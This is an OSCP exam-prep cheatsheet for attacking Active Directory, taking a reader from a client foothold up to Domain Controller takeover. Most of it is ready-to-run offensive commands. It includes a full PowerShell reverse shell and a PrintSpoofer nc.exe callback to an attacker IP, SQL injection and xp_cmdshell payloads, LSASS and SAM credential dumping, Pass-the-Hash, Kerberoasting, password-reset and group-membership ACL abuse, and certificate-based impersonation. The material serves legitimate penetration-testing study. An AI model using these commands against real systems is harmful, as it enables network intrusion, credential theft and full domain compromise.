# OSCP Active Directory Attack Cheatsheet

> A phase-by-phase playbook that mirrors **how the real OSCP AD set actually plays out** — you land on a *client* machine, escalate *locally*, steal creds, and *pivot* toward the Domain Controller. Every command is explained inline: flags, why it exists, what to look for. Modern tool first, classic/manual fallback second.
>
> **The old "DC from zero" lab walkthrough is not gone** — it's preserved intact as a worked example in **Appendix C**.

---

## ⚡ Exam-day flowchart (the one page to glance at)

```
                         ┌─────────────────────────────┐
                         │  rustscan -a <T> -- -sC -sV │   P0
                         │  88 + 389 + 445 ? ──────────┼──► it's the DC (save for later)
                         │  else ──────────────────────┼──► it's a CLIENT (start here)
                         └──────────────┬──────────────┘
                                        ▼
          ┌──────────────────────── DO I HAVE A DOMAIN CRED? ───────────────────────┐
          │ NO                                                                  YES │
          ▼                                                                         ▼
  ┌────────────────────────────┐                                   ┌──────────────────────────────┐
  │ GET A FOOTHOLD  (P1)       │                                   │ ENUMERATE THE DOMAIN  (P4)   │
  │ • web/service → shell/cred │                                   │ • BloodHound -c All  (do NOW)│
  │ • null-session → users.txt │                                   │ • nxc smb <subnet> -u -p     │
  │ • AS-REP roast (-m 18200)  │                                   │   → WHERE am I (Pwn3d!) ?    │
  │ • spray (check pass-pol!)  │                                   │ • get-desc-users, SPNs       │
  └─────────────┬──────────────┘                                   └───────────────┬──────────────┘
                │ got a SHELL but not admin?                                       │
                ▼                                                                  │
  ┌───────────────────────────┐                                                    │
  │ LOCAL PRIVESC  (P2)       │                                                    │
  │ • winPEAS                 │                                                    │
  │ • whoami /priv →          │                                                    │
  │  SeImpersonate? PrintSpoof│                                                    │
  │ • unquoted / AlwaysInstall│                                                    │
  └─────────────┬─────────────┘                                                    │
                ▼ now SYSTEM / local admin                                         │
  ┌───────────────────────────┐                                                    │
  │ HARVEST CREDS  (P3)       │                                                    │
  │ • nxc -M lsassy / --sam   │──── new hashes/creds ───► SPRAY THEM EVERYWHERE   ─┤
  │ • mimikatz logonpasswords │                                                    │
  └───────────────────────────┘                                                    │
                                                                                   ▼
                          ┌──────────── PICK A DOMAIN-PRIVESC PATH (P6) ───────────────┐
                          │ what do my cred's RIGHTS allow? (ask BloodHound)           │
                          │  SPN account?        → 6a Kerberoast  (-m 13100)           │
                          │  ACL edge?           → 6b bloodyAD reset/add/shadow        │
                          │  ADCS / certsrv?     → 6c Certipy ESC1 / ESC8   ⭐         │
                          │  signing:False?      → 6d coerce + ntlmrelayx              │
                          │  write on computer?  → 6e RBCD → getST                     │
                          │  replication rights? → 6f DCSync                           │
                          └───────────────────────────────┬────────────────────────────┘
                                                          ▼
                             ┌──────────────────────────────────────────────┐
                             │ secretsdump → Administrator NT hash          │  P6/7
                             │ → PtH to the DC (psexec -hashes :<NT>)       │
                             │ → SYSTEM on DC → grab krbtgt → Golden Ticket │
                             └──────────────────────────────────────────────┘

  ⟳ AFTER EVERY NEW CRED OR HOP: re-spray the network, re-run BloodHound, re-harvest.
  ⛔ OFF-LIMITS on the AD set: sqlmap, vuln scanners, msf auto-exploit (msf = 1 non-AD box only).
```

---

## How to read this sheet

**Placeholders**

| Token | Meaning |
| --- | --- |
| `<DC_IP>` | Domain Controller IP |
| `<TARGET>` | whatever host you're hitting right now (client or DC) |
| `<DOMAIN>` | FQDN realm, e.g. `corp.local` (⚠️ not the short NetBIOS name) |
| `<USER>` / `<PASS>` | a credential you currently hold |
| `<NT_HASH>` | the NT hash (second half of `LM:NT`) — password-equivalent |
| `<ATTACKER_IP>` | your Kali IP (`ip a`) |

**Route pattern** — most sections give you two paths:

- `▶ BEST` — the fastest modern tool.
- `↳ ALT` — the standalone / manual equivalent. Use it when the shiny tool is missing, refused, or you need to *understand* what just happened. Learn both; the ALT is what saves you when the lab is weird.

**Exam-legality tags** — because OSCP bans some tools:

| Tag | Meaning |
| --- | --- |
| `[OSCP-OK]` | Allowed on the exam. nxc/netexec, impacket, bloodhound-python, mimikatz, rubeus, certipy, evil-winrm, and anything manual. |
| `[EXAM-LIMITED]` | Allowed *with a rule.* Metasploit/meterpreter + its auto-exploits may be used against **one single machine on the entire exam, and it must NOT be a machine in the AD set.** Automated local-exploit-suggester counts. |
| `[OFF-LIMITS]` | Banned on the AD set. Automated web exploiters (sqlmap, commercial scanners, autorecon-style auto-pwn). Where one of these would genuinely be faster, you'll see a ⛔ note telling you so **and** the manual path you must take instead. |

> The "⛔ a banned tool would've nailed this" notes exist on purpose. On the exam you'll often *see* the fast illegal path (e.g. point sqlmap at a login form). The note names it so you recognise the temptation, then hands you the legal manual route.

---

## The OSCP AD mental model (read this once)

Active Directory is the central database of a Windows network — every user, computer, group, and permission lives on the **Domain Controller (DC)**. Attacking it is a conversion game: turn **what you have** into **what you want**, one step at a time.

```
         ┌─────────────────────────────────────────────────────────────┐
         │  THE OSCP AD CHAIN (this is the exam shape, not "DC from 0")  │
         └─────────────────────────────────────────────────────────────┘

  nothing ──► foothold ──► LOCAL admin ──► creds ──► map ──► lateral ──► DOMAIN admin
   (recon)    on a CLIENT   on that box   harvested  domain    to next     (own the DC)
     P0         P1             P2            P3        P4        P5          P6 ─► P7

  WHAT YOU HOLD AT EACH STEP → WHAT IT UNLOCKS NEXT
  ─────────────────────────────────────────────────
  a username                 → spray / roast for a password
  one domain password        → enumerate domain, find where it's local admin
  local admin on one host    → dump LSASS → more users' hashes/tickets
  a privileged ACL edge      → reset a password / add yourself to a group
  a vulnerable cert template → request a cert "as Administrator"
  replication rights         → DCSync every hash in the domain
  the krbtgt hash            → forge any ticket forever (Golden Ticket)
```

**Two things give you power in AD:**

1. **Credential material** — plaintext passwords, NT **hashes** (usable *as-is* via Pass-the-Hash, no cracking needed), and Kerberos **tickets** (TGT = your ID card, TGS = a pass to one service).
2. **Permissions / ACLs** — the fine-grained "Alice may reset Bob's password" rules. Attackers *chain* these: reset Bob → Bob can edit the Admins group → add myself → I'm DA. **BloodHound draws these chains for you** (Phase 4) — run it early.

**Kerberos in one breath:** you prove who you are to the DC (the KDC) and get a **TGT**. You trade the TGT for a **TGS** ticket to reach a specific service. Many AD attacks abuse how those tickets are requested, encrypted, or who's allowed to request them on your behalf (*delegation*, Phase 6e).

**The single most important OSCP habit:** every time you get a new credential, **spray it across every host and service** (`nxc smb <subnet> -u user -p pass`). Password reuse between a client and the DC is *the* intended path on most exam AD sets.

---

## Phase 0 — Recon: is this a DC or a member host?

**▶ BEST — RustScan: find open ports in seconds, then auto-hand them to nmap `[OSCP-OK]`**

```bash
rustscan -a <TARGET> --ulimit 5000 -- -Pn -sC -sV -oN nmap_full.txt
```

- RustScan sweeps all 65535 ports *fast* (SYN, massively parallel), then pipes **only the open ones** into nmap so the slow `-sC -sV` runs against a handful of ports, not the whole range — same result as a full nmap in a fraction of the time.
- Everything **after `--`** is passed straight to nmap: `-Pn` skip ping, `-sC` safe NSE scripts, `-sV` versions, `-oN` save. (No need for `-p-` here — RustScan already decided the ports.)
- `--ulimit 5000` raises the open-file limit so it scans faster without `Too many open files` errors. Bump down to `--ulimit 1000` if a flaky lab/VPN drops packets.
- ⚠️ RustScan is a *port scanner*, not an auto-exploiter — it's `[OSCP-OK]`. On a jittery VPN it can miss ports from going too fast; if results look thin, re-run with `-b 500` (lower batch size) or fall back to the nmap-only pass below.

**↳ ALT — nmap only (RustScan not installed, or you want one tool end-to-end) `[OSCP-OK]`**

```bash
nmap -Pn -sC -sV -p- <TARGET> -oA nmap_full
```

- `-Pn` skip ping (Windows often drops ICMP — without this you may declare a live host "down")
- `-sC` safe NSE scripts · `-sV` service versions · `-p-` all 65535 ports (top-1000 misses high services)
- `-oA` writes `.nmap`/`.gnmap`/`.xml` — nmap adds the extensions, don't type your own
- Slower than RustScan because the version/script phase crawls every one of the 65535 ports; fine when you only have the one box and time to spare.

**Fingerprint:** `53` DNS · `88` **Kerberos** · `135/139/445` RPC/NetBIOS/SMB · `389/636` LDAP/LDAPS · `464` kpasswd · `3268/3269` Global Catalog · `5985` WinRM · `3389` RDP.

- **88 + 389 + 445 together = Domain Controller.** Attack the *directory*, not a service.
- **No 88, but 445 + a web app / 1433 / custom service = a member CLIENT.** This is your usual OSCP starting point — the DC comes later. Your job here is to get *onto* this box (Phase 1), not to Kerberos-attack it.
- Note the **ADCS** signal early: `certsrv` on 80/443 or a `WSTEP`/`CES` endpoint → a Certificate Authority is in play → keep Phase 6c in mind.

---

## Phase 1 — Get a foothold (your first shell or credential)

**Goal:** go from outside to *one* valid credential or *one* shell on a client. On OSCP this is usually one of:

### 1a. A web app or exposed service on the client — initial access `[OSCP-OK]` (manual)

This is the most common real entry. The AD game hasn't started yet — you're popping a normal box the way you would any standalone OSCP target. The whole point is to turn an open port into a **shell or a credential**, because that credential is almost always reused in AD. Work the services in the order below.

> **Golden rules for the AD set:** (1) everything here is manual `[OSCP-OK]` — the auto-pwn tools that would do it for you are banned, see the ⛔ notes; (2) the instant you find *any* password, config, or hash, **stop and spray it** (`nxc smb <subnet> -u user -p pass`) — reuse is the intended path; (3) loot every config/backup file for creds before escalating.

**First move on every box — directory & vhost discovery (if 80/443 open):**

```bash
feroxbuster -u http://<TARGET> -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -x php,asp,aspx,txt,bak   # [OSCP-OK]
#  ↳ ALT: gobuster dir -u http://<TARGET> -w <wordlist> -x php,aspx
ffuf -u http://<TARGET> -H "Host: FUZZ.<DOMAIN>" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -fs <size>   # vhosts
whatweb http://<TARGET> ; curl -sI http://<TARGET>                   # tech stack + headers
```

- Grab the **exact product + version** from `whatweb`/`-sV`/page footers — that's what you feed a *manual* exploit search.

**Known-CVE service (the version gave it away):**

```bash
searchsploit <product> <version>                 # [OSCP-OK] local exploit-db search
searchsploit -m <id>                             # copy the PoC locally to read & run
```

- ⛔ **A banned tool would've nailed this:** `[EXAM-LIMITED]` Metasploit's matching module (or a vuln scanner) would auto-exploit this in one click — but msf is restricted to **one non-AD box**. On the AD set, read the version off `-sV`, pull the **public PoC** with searchsploit, and run it by hand. **Read any downloaded PoC before running it** — change the `LHOST`/`RHOST`/payload, don't trust it blind.

**Web login form you can't bypass — brute/spray it:**

```bash
hydra -L users.txt -P /usr/share/wordlists/rockyou.txt <TARGET> http-post-form \
  "/login.php:user=^USER^&pass=^PASS^:F=incorrect"      # [OSCP-OK] — F= the failure string
```

- Build `users.txt` from Phase 1b first; try the company name / `Welcome1` / season-year before rockyou.

**SQL injection (login bypass or data dump):**

- ⛔ **Classic banned-tool temptation:** `sqlmap` is `[OFF-LIMITS]` on the AD set — it would confirm and dump in one command. Do it manually:
  - **Auth bypass:** `' OR 1=1-- -` in the username (and variants `admin'-- -`, `' OR '1'='1`).
  - **Union dump:** find column count with `' ORDER BY N-- -` (increment until error), then `' UNION SELECT 1,2,3-- -` to see which columns echo, then pull data: `' UNION SELECT username,password,3 FROM users-- -`.
  - **Error/stacked:** MSSQL `; EXEC xp_cmdshell 'whoami'-- -` (if `xp_cmdshell` is on → RCE → shell). Great on AD boxes running MSSQL.

**File upload → webshell → shell:**

- Upload a webshell matching the stack (`.php`, `.aspx`, `.jsp`). Bypass filters: double extension `shell.php.jpg`, case `.pHp`, null byte, `Content-Type` swap, `.htaccess` trick.
- Hit the uploaded shell, then upgrade to a reverse shell:

```bash
# listener on Kali:
nc -lvnp 443
# from the webshell (Windows): use a one-liner, e.g. download nc.exe or a PowerShell rev shell:
powershell -c "$c=New-Object Net.Sockets.TCPClient('<ATTACKER_IP>',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([Text.Encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
```

**LFI / path traversal:**

- `?page=../../../../windows/win.ini` to confirm, then read app configs (`web.config`, `*.config`, `settings.php`) for DB/AD creds. Chain to RCE via log poisoning or an uploaded file if the include executes.

**MSSQL exposed (1433):** huge on AD sets — service accounts often have juicy privileges.

```bash
impacket-mssqlclient <DOMAIN>/<USER>:'<PASS>'@<TARGET> -windows-auth    # [OSCP-OK]
# inside: enable_xp_cmdshell  then  xp_cmdshell whoami   → RCE
#         or  EXEC master..xp_dirtree '\\<ATTACKER_IP>\x'  → capture/relay the SQL svc hash
nxc mssql <TARGET> -u <USER> -p <PASS> --local-auth -x whoami           # quick check
```

**Other common services:** FTP (21, anon + writable webroot), SMB shares (445, loot before creds — see Phase 4b), SNMP (161, `snmpwalk` for community strings/processes), WinRM (5985, straight to `evil-winrm` if you have a cred), NFS (2049, `showmount -e`).

**What you're hunting for (the AD payoff):** a **shell** (→ Phase 2 local privesc) *or* a **credential** in any form — plaintext, a config DB string, a service-account password, a hash to crack. The moment you have one, re-run Phase 1b/4b to see where it's valid and local admin. A foothold shell with no domain cred still works: harvest from it in Phase 3.

### 1b. No creds yet? Build a user list from the DC (null-session enum) `[OSCP-OK]`

Even starting blind, the DC often leaks a user list. `nxc` (NetExec) is the swiss-army knife:

```bash
nxc smb <DC_IP>                                   # fingerprint: realm (domain:...), signing, SMBv1, Null Auth
nxc smb <DC_IP> -u '' -p '' --shares              # anonymous share list
nxc smb <DC_IP> -u '' -p '' --pass-pol            # lockout policy — READ THIS BEFORE SPRAYING
nxc smb <DC_IP> -u '' -p '' --rid-brute 4000 > rid.txt   # SIDs → names
```

- `-u '' -p ''` = null session. `signing:True` = SMB relay is dead (remember for 6d). `Null Auth:True` = anonymous works.
- ⚠️ **Anonymous auth ≠ authorization.** `[+] DOMAIN\:` + `STATUS_ACCESS_DENIED` on `--shares` means you connected but that call is ACL'd off — normal, enumerate shares later with creds. The call that matters here is `--rid-brute`.
- `--rid-brute 4000` walks RIDs 500→4000 via SAMR. **Bump the range** — defaults stop ~1000 and miss accounts at 1100+.

Turn the RID dump into a clean `users.txt`:

```bash
grep 'SidTypeUser' rid.txt | awk '{print $6}' | awk -F'\\\\' '{print $2}' | grep -v '\$$' | sort -u > users.txt
```

- keep users (drop groups) → take the `DOMAIN\user` field *(eyeball a raw line first; column index shifts between nxc versions)* → split on `\` keep the name → drop machine accounts (`...$`) → dedupe.
- ⚠️ Only **domain** accounts auth via Kerberos — drop the DC's local SAM accounts (`HOSTNAME\Administrator`, `None` artifacts).
- ⚠️ Don't use `cut -d'\\'` — `cut` needs a single-char delimiter; that's why we `awk -F'\\\\'`.

`↳ ALT [OSCP-OK]`: `enum4linux-ng -A <DC_IP>` (modern rewrite of enum4linux) · LDAP anon bind `ldapsearch -x -H ldap://<DC_IP> -s base namingcontexts` · `-u guest -p ''` if null is refused.

### 1c. Validate users over Kerberos (no creds needed) `[OSCP-OK]`

Fix name resolution first — Kerberos tools fail with *Wrong Realm* if you feed them the NetBIOS name:

```bash
nxc smb <DC_IP>                                        # the (domain:...) tag = the TRUE realm
sudo sh -c 'echo "<DC_IP> <DOMAIN> dc01.<DOMAIN>" >> /etc/hosts'
```

- `sh -c '...'` because `sudo echo >>` runs the *redirect* as you, not root — the whole line must be root.

```bash
kerbrute userenum -d <DOMAIN> --dc <DC_IP> users.txt | tee kerb.txt   # [OSCP-OK]
```

- The KDC answers valid vs invalid users differently — a free oracle, no auth, no lockouts.
- `--dc <DC_IP>` raw IP (local DNS for the domain will fail otherwise).
- 💡 **Bonus:** kerbrute auto-dumps an **AS-REP hash for free** whenever it hits a pre-auth-disabled account — userenum doubles as roasting (see 1d).

### 1d. First password without creds — AS-REP Roasting `[OSCP-OK]`

**Why it works:** an account flagged `DONT_REQUIRE_PREAUTH` skips the "prove you know the password first" step, so *anyone* can request a blob encrypted with that user's password-derived key → crack it offline, zero lockouts.

```bash
impacket-GetNPUsers <DOMAIN>/ -usersfile users.txt -dc-ip <DC_IP> -no-pass -format hashcat | tee asrep.txt
```

- trailing `/` + `-no-pass` = unauthenticated request · `-format hashcat` = ready to crack.

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt      # [OSCP-OK]
```

- ⚠️ **READ THE ETYPE** in the hash's `$krb5asrep$N$` field: `$23$` (RC4) → `-m 18200`; `$18$` (AES256) → `-m 19900`.

### 1e. First password without creds — Password Spraying `[OSCP-OK]`

```bash
nxc smb <DC_IP> -u users.txt -p 'Season2024!' --continue-on-success
```

- one password × many users · `--continue-on-success` don't stop at the first hit.
- ⚠️ **Check `--pass-pol` first** — if lockout threshold is 3–5, two sprays can lock the domain and burn your exam. Space them out; stay under the threshold.
- Common spray candidates: `CompanyName123`, `Welcome1`, `Password1`, `<Season><Year>!`, the company name, anything you looted in 1a.

> ✅ **End of Phase 1 you should have:** at least one valid `<USER>:<PASS>` (or a shell on a client). Now the AD game really starts.

---

## Phase 2 — Local Privilege Escalation (the exam's most-missed phase)

**Situation:** you have a shell or creds as a *low-privilege* user on a client, but you are **not** local admin / SYSTEM yet. You cannot dump other users' creds until you are. This whole phase is "become admin on THIS one box."

> This is Windows local privesc, not AD-specific — but it's where OSCP AD sets are won or lost. Get a real shell first (`evil-winrm`, a reverse shell, or RDP), then enumerate.

### 2a. Enumerate `[OSCP-OK]`

```powershell
# upload and run one of these on the target:
winPEASany.exe quiet                 # the standard automated enumerator  [OSCP-OK]
# or PowerShell:
. .\PrivescCheck.ps1; Invoke-PrivescCheck -Extended
```

- ⚠️ `[EXAM-LIMITED]`: Metasploit's `local_exploit_suggester` would list local-privesc CVEs instantly — but msf is limited to one non-AD machine. **winPEAS is `[OSCP-OK]` and does the same enumeration.** Use it.

### 2b. The usual OSCP wins `[OSCP-OK]`

| What winPEAS flags | Attack | Tool |
| --- | --- | --- |
| **`SeImpersonatePrivilege`** (service accounts, IIS, MSSQL) | Potato → SYSTEM | `PrintSpoofer.exe -i -c cmd` or `GodPotato -cmd cmd` or `JuicyPotatoNG` |
| Unquoted service path w/ writable dir | drop a binary in the path | `sc qc <svc>`, write `C:\Program.exe` |
| Service binary / registry writable | replace the binary, restart svc | `sc config` / `accesschk` |
| `AlwaysInstallElevated` = 1 (both reg keys) | install a malicious MSI as SYSTEM | `msfvenom` MSI payload* |
| Stored creds | reuse | `cmdkey /list`, registry `winlogon`, `*.config`, unattend.xml |
| Scheduled task running as admin, writable | hijack its script | `schtasks /query /fo LIST /v` |
| Kernel CVE from build number | public PoC | **manual PoC**, not msf, on AD set |

\* `msfvenom` the *payload* is fine `[OSCP-OK]`; it's the msf *auto-exploitation* that's `[EXAM-LIMITED]`.

**SeImpersonate is the single most common OSCP client-privesc.** If you see it, go straight for a Potato:

```powershell
PrintSpoofer.exe -i -c "C:\Users\Public\nc.exe <ATTACKER_IP> 443 -e cmd.exe"
```

> ✅ **End of Phase 2:** you're `NT AUTHORITY\SYSTEM` (or local Administrator) on one client. Now you can harvest.

---

## Phase 3 — Credential Harvesting (turn one box into many creds)

**Why:** LSASS memory and the local SAM hold the hashes/tickets of **everyone who logged into this box** — including domain admins who RDP'd in. These are your lateral-movement fuel. **Requires local admin / SYSTEM** (that's why Phase 2 came first).

### 3a. Remote dump from Kali (you hold local-admin creds/hash) `[OSCP-OK]`

```bash
# ▶ BEST — one command, parses for you:
nxc smb <TARGET> -u Administrator -H <NT_HASH> -M lsassy          # LSASS → hashes/tickets
nxc smb <TARGET> -u Administrator -H <NT_HASH> --sam --lsa        # local SAM + LSA secrets
```

- `-M lsassy` authenticates, confirms local-admin, dumps & parses LSASS in one go. Fastest when sweeping many hosts with one admin cred.
- ⚠️ **Local admin is required — DCSync rights are NOT enough for LSASS.** Confirm `(Pwn3d!)` first (`nxc smb <TARGET> -u .. -H ..`).
- `--local-auth` if the account is a *local* (SAM) admin rather than a domain one.

```bash
# ↳ ALT — standalone, more control / Kerberos / specific dump method:
lsassy -d <DOMAIN> -u Administrator -H <NT_HASH> <TARGET>
secretsdump.py <DOMAIN>/Administrator@<TARGET> -hashes :<NT_HASH>   # SAM/LSA/cached remotely
```

### 3b. On-host (you have a SYSTEM shell) `[OSCP-OK]`

```
mimikatz # privilege::debug
mimikatz # sekurlsa::logonpasswords        # LSASS: hashes, tickets, sometimes plaintext
mimikatz # lsadump::sam                     # local SAM hashes
mimikatz # sekurlsa::ekeys                  # AES Kerberos keys (for -k attacks)
```

`↳ ALT` (no mimikatz / AV eats it): dump LSASS to disk with a LOLBIN then parse **offline on Kali** —

```powershell
# on target (Task Manager > lsass.exe > Create dump file, OR:)
rundll32 C:\windows\system32\comsvcs.dll, MiniDump <lsass_PID> C:\temp\l.dmp full
```

```bash
# on Kali:
pypykatz lsa minidump l.dmp
```

**Reading results:** recovered material belongs only to *this* box's sessions. Empty output = no privileged logons here, or Credential Guard / RunAsPPL / EDR blocked it → try another host where a privileged user has a session. Modern Windows often withholds plaintext but still yields NT hashes and tickets — which is all you need (Pass-the-Hash / Pass-the-Ticket).

> ✅ **End of Phase 3:** a pile of `user:NThash` (and maybe tickets). **Spray every one across the network before moving on.**

---

## Phase 4 — Domain Enumeration (map before you move)

**Do this the moment you hold ANY domain cred — not last.** BloodHound computes the ACL chains that manual enum almost never finds.

### 4a. BloodHound `[OSCP-OK]`

```bash
# ▶ Collect from Kali (no Windows foothold needed):
bloodhound-python -u '<USER>' -p '<PASS>' -d <DOMAIN> -ns <DC_IP> -c All --zip
```

- `-ns <DC_IP>` use the DC as nameserver (no local DNS) · `-c All` users, groups, ACLs, sessions, trusts · `--zip` bundle → ingest into **BloodHound CE** (Administration → File Ingest).

```
# ↳ ALT from a Windows foothold:
SharpHound.exe -c All          # richer session/edge data; produces the pretty DCSync edge
```

**Queries that matter (Cypher tab):**

```cypher
MATCH (u:User {dontreqpreauth:true}) RETURN u                 // AS-REP roastable
MATCH (u:User)WHERE u.hasspn=true RETURN u                    // Kerberoastable
MATCH p=(n)-[:GetChangesAll|GetChanges]->(d:Domain) RETURN p  // who can DCSync
MATCH p=(n)-[:GenericAll|WriteDacl|ForceChangePassword|AddMember|GenericWrite]->(m) RETURN p  // spendable ACLs
MATCH p=shortestPath((u {owned:true})-[*1..]->(g:Group {name:"DOMAIN ADMINS@"+toUpper("<DOMAIN>")})) RETURN p
```

- Mark your owned principals (`owned:true`) → use **Pathfinding**: start = owned user, end = `DOMAIN ADMINS@<DOMAIN>`.
- ⚠️ Search **full principals** `USER@DOMAIN.LOCAL`, not short names.
- ⚠️ With `bloodhound-python` data, CE may not synthesize the pretty `DCSync` edge — query the raw `GetChangesAll`/`GetChanges` edges above.

### 4b. Quick cred-leak checks with any domain cred `[OSCP-OK]`

```bash
nxc ldap <DC_IP> -u <USER> -p <PASS> -M get-desc-users     # passwords hidden in description fields
nxc ldap <DC_IP> -u <USER> -p <PASS> --kerberoasting kr.txt  # SPN accounts (see 6a)
nxc smb  <DC_IP> -u <USER> -p <PASS> --shares               # now-authenticated shares = loot
nxc smb  <subnet> -u <USER> -p <PASS>                       # WHERE is this cred local admin? (Pwn3d!)
```

- That last one is gold: it tells you which hosts to pivot to in Phase 5.
- Custom SMB shares (not `ADMIN$/C$/IPC$/NETLOGON/SYSVOL`) are 🎯 — humans stash backups/configs/creds there. Decode any blob: `base64 -d` (pipe again if the output still looks like base64 — devs double-encode).

---

## Phase 5 — Lateral Movement (reuse creds to reach the next box)

**Idea:** a cred/hash from Phase 3 is probably local admin somewhere else. Move there, harvest again, repeat toward the DC.

### 5a. Pass-the-Hash — auth with the NT hash itself `[OSCP-OK]`

**Why it works:** NTLM proves identity *with the hash*; no plaintext needed. Requirement: the account is **local admin** on the target (`(Pwn3d!)`).

```bash
# ▶ get a shell:
nxc smb <TARGET> -u Administrator -H <NT_HASH> -x whoami        # quick verify, no shell
impacket-psexec Administrator@<TARGET> -hashes :<NT_HASH>        # SYSTEM shell (ADMIN$ + service)
impacket-wmiexec Administrator@<TARGET> -hashes :<NT_HASH>       # quieter, no service created
evil-winrm -i <TARGET> -u Administrator -H <NT_HASH>             # if WinRM (5985) is open
```

- `-hashes` format is `LM:NT` — **mind the leading colon** when you only have NT.
- psexec → `nt authority\system`. **SMB *signing* blocks relay, NOT PtH** — PtH still works with signing on.
- Pick by footprint: `wmiexec`/`atexec` are stealthier than `psexec`; `evil-winrm` is the nicest shell when 5985 is up.

### 5b. Overpass-the-Hash — NT hash → Kerberos ticket `[OSCP-OK]`

When a host only accepts Kerberos (or you want a TGT to reuse):

```bash
impacket-getTGT <DOMAIN>/<USER> -hashes :<NT_HASH>     # → <USER>.ccache
export KRB5CCNAME=<USER>.ccache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<host.fqdn>   # -k use ticket, FQDN required
```

`↳ ALT` on Windows: `Rubeus.exe asktgt /user:<USER> /rc4:<NT_HASH> /ptt`

### 5c. Pass-the-Ticket — reuse a stolen ticket `[OSCP-OK]`

You dumped a `.kirbi`/`.ccache` in Phase 3:

```bash
export KRB5CCNAME=/path/stolen.ccache       # Linux impacket -k
```

`↳ ALT` Windows: `Rubeus.exe ptt /ticket:<file.kirbi>` then use normally.

### 5d. RDP `[OSCP-OK]`

```bash
xfreerdp /u:<USER> /p:<PASS> /d:<DOMAIN> /v:<TARGET> +clipboard /dynamic-resolution
xfreerdp /u:<USER> /pth:<NT_HASH> /v:<TARGET>          # RDP with a hash (if Restricted Admin on)
```

> 🔁 After each hop: re-run Phase 3 (harvest) and Phase 4b (where am I admin now?). You're laddering toward a Domain Admin's session or the DC.

---

## Phase 6 — Domain Privilege Escalation (own the domain)

Pick the technique based on what **BloodHound** (4a) and your rights show. These are roughly ordered easy→advanced.

### 6a. Kerberoasting / AS-REP Roasting (with creds now) `[OSCP-OK]`

**Kerberoast — why it works:** any domain user can request a **TGS** for any account that has an **SPN** (service accounts). The ticket is encrypted with the service account's password hash → crack offline. Service accounts often have weak, never-expiring passwords.

```bash
impacket-GetUserSPNs <DOMAIN>/<USER>:'<PASS>' -dc-ip <DC_IP> -request -outputfile tgs.txt
hashcat -m 13100 tgs.txt /usr/share/wordlists/rockyou.txt      # $23$ RC4; use -m 19700 for $18$ AES
```

**AS-REP roast** (if you skipped 1d now that you have more users): same as 1d. `hashcat -m 18200`.

`↳ ALT` Windows: `Rubeus.exe kerberoast /outfile:tgs.txt`

### 6b. ACL Abuse — spend the edges BloodHound found `[OSCP-OK]`

BloodHound *finds* edges; here's how to *spend* them. Modern tool: **bloodyAD** (clean Linux one-liners). Classic alt in each row.

**You have `ForceChangePassword` or `GenericAll`/`GenericWrite` over a USER → reset their password:**

```bash
bloodyAD -u <USER> -p '<PASS>' -d <DOMAIN> --host <DC_IP> set password <TARGET_USER> 'NewPass123!'
```

`↳ ALT`: `net rpc password "<TARGET_USER>" "NewPass123!" -U "<DOMAIN>/<USER>%<PASS>" -S <DC_IP>` · or `rpcclient -U <USER> <DC_IP> -c 'setuserinfo2 <TARGET_USER> 23 NewPass123!'`

> ⚠️ Resetting a password is **loud and destructive** — it breaks the account for its real user. On a real engagement, prefer **Shadow Credentials** (below) which don't change the password. On OSCP labs a reset is usually fine.

**You have `GenericAll`/`AddMember` over a GROUP → add yourself:**

```bash
bloodyAD -u <USER> -p '<PASS>' -d <DOMAIN> --host <DC_IP> add groupMember 'Domain Admins' <USER>
```

`↳ ALT`: `net rpc group addmem "Domain Admins" "<USER>" -U "<DOMAIN>/<USER>%<PASS>" -S <DC_IP>`

**You have `GenericAll`/`GenericWrite` over a USER/COMPUTER → Shadow Credentials (no password change):**

Add a certificate to the target's `msDS-KeyCredentialLink`, then auth as them via PKINIT:

```bash
certipy shadow auto -u <USER>@<DOMAIN> -p '<PASS>' -account <TARGET> -dc-ip <DC_IP>
# → prints the target's NT hash + a TGT, no password touched
```

`↳ ALT`: `pywhisker -d <DOMAIN> -u <USER> -p <PASS> --target <TARGET> --action add` then `PKINITtools/gettgtpkinit.py`.

**You have `GenericWrite` over a USER → Targeted Kerberoast (no SPN exists yet):**

Temporarily set an SPN on them, roast it, remove it:

```bash
targetedKerberoast.py -d <DOMAIN> -u <USER> -p '<PASS>' --dc-ip <DC_IP>
hashcat -m 13100 ...
```

### 6c. ADCS — Certificate abuse with Certipy `[OSCP-OK]`

**What ADCS is:** some domains run a **Certificate Authority** that issues login certificates. A cert can be used to authenticate as whoever it names — so a *misconfigured template* that lets you put "Administrator" on your own cert = instant takeover. These misconfigs are catalogued **ESC1–ESC16**. This is now in the OSCP syllabus and is a *very* common exam path.

**Step 1 — find vulnerable configs (always start here):**

```bash
certipy find -u <USER>@<DOMAIN> -p '<PASS>' -dc-ip <DC_IP> -vulnerable -stdout
```

- Reads every template + CA setting and tells you which ESC(s) apply. If a line says `ESC1`, go to the ESC1 recipe.

**The full ESC catalogue (what each one is, in plain English):**

| ESC | What's misconfigured | Why it's game over |
| --- | --- | --- |
| **ESC1** ⭐ | A template lets a low-priv user **supply any subject name (SAN)** and is for client auth | Request a cert that says "I am Administrator" → auth as Administrator. The classic. |
| **ESC2** | Template has **Any Purpose** (or no) EKU | Cert is valid for anything, incl. auth as any user. Abuse like ESC1. |
| **ESC3** | Template is an **Enrollment Agent** | Get an agent cert → request certs *on behalf of* other users (incl. admins). |
| **ESC4** ⭐ | You have **write/GenericAll over the template object** | Rewrite the template into an ESC1, abuse it, (restore it). Control → config → takeover. |
| **ESC5** | You control **CA-related AD objects** (PKI container, CA computer) | Full CA compromise via object takeover. |
| **ESC6** | CA has the **`EDITF_ATTRIBUTESUBJECTALTNAME2`** flag set | SAN injection works on *any* template → ESC1 everywhere. |
| **ESC7** | You hold **CA management rights** (ManageCA / ManageCertificates) | Approve your own failed requests, or flip on ESC6. |
